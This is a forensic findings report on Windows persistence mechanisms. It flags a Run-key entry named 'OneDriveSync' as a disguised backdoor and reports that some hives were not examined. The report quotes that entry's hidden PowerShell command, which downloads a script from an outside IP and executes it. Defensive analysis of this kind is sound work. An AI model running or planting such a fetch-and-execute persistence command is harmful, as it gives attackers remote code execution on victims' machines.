## Persistence Mechanisms Found

**⚠️ Note:** The examination was incomplete — user-level Run keys (NTUSER.DAT) and services could not be examined because those registry hives were not in the evidence tree. The following are the mechanisms that *were* found:

### Registry Run Keys (Logon)

| Name | Command | Severity |
|------|---------|----------|
| **OneDriveSync** | `powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.147/s.ps1')"` | **🚨 MALICIOUS** |
| SecurityHealth | `%windir%\system32\SecurityHealthSystray.exe` | Benign (Windows built-in) |

### Scheduled Tasks

| Name | Severity |
|------|----------|
| MicrosoftEdgeUpdateTaskMachineCore | Benign (Microsoft Edge automatic update) |

---

## Malicious Finding

**OneDriveSync** is a **fake persistence entry masquerading as a Windows component**. The malicious indicators:

1. **Hidden execution**: `-nop` (no profile) and `-w hidden` (hidden window) suppress visibility
2. **Remote code download**: Uses `IEX (Invoke-Expression)` to execute downloaded PowerShell from an external IP (`http://198.51.100.147/s.ps1`)
3. **Fake name**: Mimics legitimate OneDrive behavior to blend in
4. **Installation date**: 2026-03-14 at 22:58:03

This entry will execute the malicious script every time a user logs on to the workstation. The script's actual behavior depends on what's served from that IP, but this is clearly **backdoor/remote access malware**.